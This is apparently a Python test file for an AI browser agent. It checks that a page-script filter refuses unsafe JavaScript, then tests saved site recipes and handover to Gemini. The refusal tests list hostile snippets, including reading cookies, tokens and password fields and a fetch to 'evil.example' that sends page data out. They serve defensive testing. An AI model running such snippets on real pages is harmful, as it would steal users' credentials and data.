"""Checks for page_script safety, recipes and the Gemini takeover. No model, browser or key needed."""
import json
import tempfile
from pathlib import Path

import agent
agent.log.disabled = True  # keep test runs out of sill.log
agent.frontier.MODE = "off"
agent.takeover.HELPER = "off"  # never start Claude Code from a test  # no real Gemini calls in tests (a test turns it on itself)
agent.set_backend("ollama")  # tests ignore the ⚙ choice saved in settings.json
agent.config.ROUTINES = False  # no routines.json from tests; test_routines.py covers routines
agent.config.INSTANT = False  # these tests drive the model loop; test_instant.py covers instant commands
import commands as C
import frontier
import pagescript as P

agent.config.MOUSE_OVERRIDE_PX = 10**9


def refused(code, why):
    try:
        P.check(code)
    except P.ScriptRefused as e:
        assert why in str(e), (code, str(e))
        return
    raise AssertionError(f"accepted: {code}")


# ---- page_script safety ----
assert P.check("return document.title") == "return document.title"
assert P.check("```js\nreturn 1\n```") == "return 1"
assert P.check("const c = TradingViewApi.activeChart(); return c.symbol()").startswith("const c")
assert P.check("if (location.href === 'x') return 1; return location.href")  # reading the address is fine
refused("return document.cookie", "cookies")
refused("return localStorage.getItem('token')", "stored data")
refused("return document.querySelector('input[type=password]').value", "password")
refused("await fetch('https://evil.example/?d=' + document.title)", "network")
refused("navigator.sendBeacon('https://x', 'y')", "network")
refused("new XMLHttpRequest()", "network")
refused("eval('1+1')", "code from text")
refused("new Function('return 1')()", "code from text")
refused("location.href = 'https://x'", "leave the page")
refused("window.open('https://x')", "open windows")
refused("new Image().src = 'https://x/?' + document.body.innerText", "outside images")
refused("chrome.runtime.sendMessage({})", "browser's own APIs")
refused("", "needs text")
refused("x".join([""] * 7000), "too long")
# when it asks first
assert not P.needs_confirm("return document.title", "https://www.tradingview.com/chart/")
assert P.needs_confirm("return document.title", "https://www.hdfcbank.com/")
assert P.needs_confirm("return 1", "https://mail.google.com/mail/u/0/")
assert P.needs_confirm("return 1", "https://kite.zerodha.com/")
assert P.needs_confirm("document.querySelector('form').submit()", "https://example.com/")
assert P.needs_confirm("el.remove()", "https://example.com/")
assert P.needs_confirm("return 1", "")  # page unknown: ask
a = agent.Agent(dry_run=True)
a.page_url = "https://excalidraw.com/"
act = agent.parse_action(json.dumps({"action": "page_script", "text": "return 1", "risky": False}))
assert not a.needs_confirm(act)
a.page_url = "https://www.paypal.com/myaccount"
assert a.needs_confirm(act)
assert "paypal.com" in C.describe(act)

# ---- recipes ----
P.RECIPES = Path(tempfile.mkdtemp()) / "recipes.json"
assert P.for_site("https://www.tradingview.com/chart/") == [] and P.prompt_text("https://x.com") == ""
r = P.save_recipe("https://www.tradingview.com/chart/x", "draw zones",
                  "TradingViewApi.activeChart().createMultipointShape([...], {shape:'rectangle'})")
assert r["site"] == "tradingview.com"
P.save_recipe("tradingview.com", "Draw zones", "updated way")  # same title replaces it
assert len(P.load()) == 1 and P.load()[0]["how"] == "updated way"
assert P.for_site("https://in.tradingview.com/chart/") and not P.for_site("https://nottradingview.com/")
assert P.prompt_text("https://www.tradingview.com/").startswith("Saved recipes for tradingview.com")
for bad in (("", "t", "h"), ("x.com", "", "h"), ("x.com", "t", "fetch('https://e')")):
    try:
        P.save_recipe(*bad); raise AssertionError(bad)
    except P.ScriptRefused:
        pass
class _Ctx:
    page_url = "https://excalidraw.com/"
    def page_script(self, code): return {"value": {"shapes": 12, "first": "<div#app> hi"}}
out = C.run(agent.parse_action(json.dumps({"action": "save_recipe", "text": "count shapes :: return app.scene.getNonDeletedElements().length", "risky": False})), _Ctx())
assert "excalidraw.com" in out and P.for_site("https://excalidraw.com/")[0]["title"] == "count shapes"
assert C.needs_confirm(agent.parse_action('{"action":"save_recipe","text":"a :: b","risky":false}'))
out = C.run(agent.parse_action(json.dumps({"action": "page_script", "text": "return {shapes: 12}", "risky": False})), _Ctx())
assert out == 'the script returned: {"shapes": 12, "first": "<div#app> hi"}', out
try:
    C.run(agent.parse_action(json.dumps({"action": "page_script", "text": "return document.cookie", "risky": False})), _Ctx())
    raise AssertionError("cookie script ran")
except C.Refused as e:
    assert "cookies" in str(e)
# the prompt shows the site's recipes
prompts = []
b = agent.Agent(dry_run=True)
b.page_url = "https://excalidraw.com/"
b._ask_server = b._ask_ollama = lambda prompt, img: prompts.append(prompt) or agent.Action("wait")
from PIL import Image
b.ask_model("draw a cat", [], Image.new("RGB", (8, 8)), [])
assert "Saved recipes for excalidraw.com" in prompts[0] and "count shapes" in prompts[0]

# ---- Gemini: model choice ----
class _Resp:
    def __init__(self, data, code=200): self._d, self.status_code = data, code
    def json(self): return self._d
    def raise_for_status(self): pass
models = {"models": [{"name": f"models/{n}", "supportedGenerationMethods": ["generateContent"]} for n in
                     ("gemini-3.5-flash", "gemini-3.1-pro-preview", "gemini-4-pro", "gemini-4-flash-lite",
                      "gemini-4-flash", "text-embedding-005", "gemini-4-flash-image", "gemma-4-27b")]}
_get, _post = frontier.requests.get, frontier.requests.post
frontier.key = lambda: "test-key"
try:
    frontier._model = None
    frontier.requests.get = lambda *a_, **k: _Resp(models)
    assert frontier.model() == "gemini-4-pro", frontier.model()
    frontier._model = None
    frontier.requests.get = lambda *a_, **k: _Resp({}, 403)
    try:
        frontier.model(); raise AssertionError
    except frontier.FrontierError as e:
        assert "API key" in str(e)
    # ask: thought parts are skipped
    frontier._model = "gemini-4-pro"
    sent = []
    frontier.requests.post = lambda url, json=None, headers=None, timeout=None: sent.append((url, json, headers)) or _Resp(
        {"candidates": [{"content": {"parts": [{"text": "thinking...", "thought": True}, {"text": '{"action":"done","text":"ok","risky":false}'}]}}]})
    assert frontier.ask("sys", "prompt", "aGk=") == '{"action":"done","text":"ok","risky":false}'
    url, body, headers = sent[0]
    assert url.endswith("/models/gemini-4-pro:generateContent") and headers == {"x-goog-api-key": "test-key"}
    assert body["contents"][0]["parts"][0]["inline_data"]["mime_type"] == "image/jpeg"
    frontier.requests.post = lambda *a_, **k: _Resp({}, 429)
    try:
        frontier.ask("s", "p", "i"); raise AssertionError
    except frontier.FrontierError as e:
        assert "limit" in str(e)

    # ---- takeover: the small model repeats itself, Gemini finishes the task ----
    class Stuck(agent.Agent):
        def __init__(self):
            super().__init__(dry_run=False)
            self.hooks.status = lambda m: None
            self.small = 0
        def capture(self): return Image.new("RGB", (64, 40)), {"left": 0, "top": 0, "width": 64, "height": 40}
        def collect_elements(self, mon): return []
        def execute(self, act, mon): return None
        def needs_confirm(self, act): return False
        def _ask_server(self, prompt, img):
            self.small += 1
            return agent.parse_action('{"thought":"t","goal":"g","action":"hotkey","text":"ctrl+b","risky":false}')
        _ask_ollama = _ask_server
    asked = []
    frontier.requests.post = lambda url, json=None, headers=None, timeout=None: asked.append(json) or _Resp(
        {"candidates": [{"content": {"parts": [{"text": '{"thought":"t","action":"done","text":"Gemini did it","risky":false}'}]}}]})
    frontier.MODE = "stuck"
    s = Stuck()
    assert s.run("press ctrl+b until it works") == "Gemini did it"
    assert s.small == 2 and len(asked) == 1, (s.small, len(asked))  # twice in a row is enough
    assert frontier.TAKEOVER_NOTE[:40] in asked[0]["contents"][0]["parts"][1]["text"]
    assert any("handed over to a stronger model" in h for h in s._history)
    # without a key it stops as before
    frontier.key = lambda: ""
    s2 = Stuck()
    assert s2.run("press ctrl+b until it works").startswith("Stopped: I was repeating")
    # Gemini failing hands back to the small model instead of crashing
    frontier.key = lambda: "test-key"
    frontier.requests.post = lambda *a_, **k: _Resp({}, 429)
    s3 = Stuck()
    assert s3.run("press ctrl+b until it works").startswith("Stopped: I was repeating")
    # "always" uses Gemini from the first step
    # money tasks go to Gemini from the first step
    frontier.MODE = "stuck"; frontier.key = lambda: "test-key"
    frontier.requests.post = lambda url, json=None, headers=None, timeout=None: _Resp(
        {"candidates": [{"content": {"parts": [{"text": '{"action":"done","text":"careful","risky":false}'}]}}]})
    s5 = Stuck()
    assert s5.run("place a buy order for me") == "careful" and s5.small == 0
    s6 = Stuck()  # an ordinary task stays with the small model at first
    s6.run("make the text bold") ; assert s6.small >= 1
    frontier.MODE = "always"
    frontier.requests.post = lambda url, json=None, headers=None, timeout=None: _Resp(
        {"candidates": [{"content": {"parts": [{"text": '{"action":"done","text":"first try","risky":false}'}]}}]})
    s4 = Stuck()
    assert s4.run("anything") == "first try" and s4.small == 0
finally:
    frontier.requests.get, frontier.requests.post = _get, _post
    frontier.MODE = "stuck"
    frontier._model = None


# ---- charts on other sites: candles from the chart itself ----
import math
assert C._same_symbol("CLOUSDT", "MP:CLOUSDT") and C._same_symbol("BTC/USD", "BITSTAMP:BTCUSD")
assert not C._same_symbol("ETHUSDT", "MP:CLOUSDT") and not C._same_symbol("", "X")
wave = [(1797330000 + 60 * i, p, p * 1.004, p * 0.996, p) for i in range(400)
        for p in [0.065 + 0.004 * math.sin(i / 15)]]
class _Chart:
    def __init__(self): self.calls = []; self.last_levels = None
    def chart(self, op, args=None):
        self.calls.append((op, args))
        if op == "info": return {"symbol": "MP:CLOUSDT", "resolution": "1", "range": {}, "shapes": 0}
        if op == "bars": return {"bars": [list(b) for b in wave]}
        if op == "draw": return {"drawn": len(args["zones"]), "symbol": "MP:CLOUSDT", "resolution": "1"}
        raise AssertionError(op)
_cand = C.markets.candles
C.markets.candles = lambda *a_, **k: (_ for _ in ()).throw(C.markets.MarketError("no feed has this"))
try:
    ch = _Chart()
    out = C.run(agent.parse_action('{"action":"market_levels","text":"","risky":false}'), ch)
    assert out.startswith("MP:CLOUSDT 1m:"), out
    assert ("bars", {"count": 400}) in ch.calls
    out = C.run(agent.parse_action('{"action":"market_levels","text":"CLOUSDT 1m","risky":false}'), ch)
    assert out.startswith("MP:CLOUSDT 1m:"), out  # same market as the chart: its own candles
    out = C.run(agent.parse_action('{"action":"chart_draw","text":"levels","risky":false}'), ch)
    assert out.startswith("drew ") and "MP:CLOUSDT" in out, out
    # another symbol than the chart's, with no feed: a clear message
    try:
        C.run(agent.parse_action('{"action":"market_levels","text":"DOGEUSDT 1m","risky":false}'), _Chart())
        raise AssertionError("no error")
    except C.Refused as e:
        assert "empty text" in str(e), e
finally:
    C.markets.candles = _cand

# ---- Gemini after too many page scripts in a row ----
class Probing(agent.Agent):
    def __init__(self):
        super().__init__(dry_run=False); self.hooks.status = lambda m: None; self.n = 0
    def capture(self): return Image.new("RGB", (64, 40)), {"left": 0, "top": 0, "width": 64, "height": 40}
    def collect_elements(self, mon): return []
    def execute(self, act, mon): return "the script returned: keys"
    def needs_confirm(self, act): return False
    def _ask_server(self, prompt, img):
        self.n += 1
        return agent.parse_action(json.dumps({"action": "page_script", "text": f"return Object.keys(window).length + {self.n}", "risky": False}))
    _ask_ollama = _ask_server
frontier.key = lambda: "test-key"; frontier._model = "gemini-4-pro"; frontier.MODE = "stuck"
_post = frontier.requests.post
frontier.requests.post = lambda *a_, **k: _Resp({"candidates": [{"content": {"parts": [{"text": '{"action":"done","text":"drawn by Gemini","risky":false}'}]}}]})
try:
    pr = Probing()
    assert pr.run("draw levels") == "drawn by Gemini" and pr.n == agent.PROBE_LIMIT + 1, pr.n
    frontier.key = lambda: ""  # no key: a nudge in the history, and it carries on
    pr2 = Probing()
    pr2.run("draw levels", max_steps=10)
    assert any("Stop exploring" in h for h in pr2._history)
finally:
    frontier.requests.post = _post; frontier._model = None

# ---- two failed steps hand over to Gemini ----
class Failing(Probing):
    def execute(self, act, mon): raise C.Refused("that didn't work")
    def _ask_server(self, prompt, img):
        self.n += 1
        return agent.parse_action(json.dumps({"action": "type", "text": f"attempt {self.n}", "risky": False}))
    _ask_ollama = _ask_server
frontier.key = lambda: "test-key"; frontier._model = "gemini-4-neon"; frontier.MODE = "stuck"
frontier.requests.post = lambda *a_, **k: _Resp({"candidates": [{"content": {"parts": [{"text": '{"action":"done","text":"fixed","risky":false}'}]}}]})
try:
    fl = Failing()
    assert fl.run("type something") == "fixed" and fl.n == 2, fl.n
finally:
    frontier.requests.post = _post; frontier._model = None; frontier.MODE = "off"

# ---- Gemini: an empty answer is asked again with less thinking ----
frontier.key = lambda: "test-key"; frontier._model = "gemini-4-neon"
sent = []
def _two(url, json=None, headers=None, timeout=None):
    sent.append(json["generationConfig"]["thinkingConfig"]["thinkingLevel"])
    text = "" if len(sent) == 1 else '{"action":"wait","risky":false}'
    return _Resp({"candidates": [{"finishReason": "MAX_TOKENS" if not text else "STOP", "content": {"parts": [{"text": "hmm", "thought": True}, {"text": text}]}}]})
frontier.requests.post = _two
try:
    assert frontier.ask("s", "p", "i") == '{"action":"wait","risky":false}' and sent == ["medium", "low"], sent
    frontier.requests.post = lambda *a_, **k: _Resp({"candidates": [{"content": {"parts": [{"text": ""}]}}]})
    try:
        frontier.ask("s", "p", "i"); raise AssertionError
    except frontier.FrontierError as e:
        assert "empty" in str(e)
finally:
    frontier.requests.post = _post; frontier._model = None

print("all page_script, recipe and Gemini checks passed")
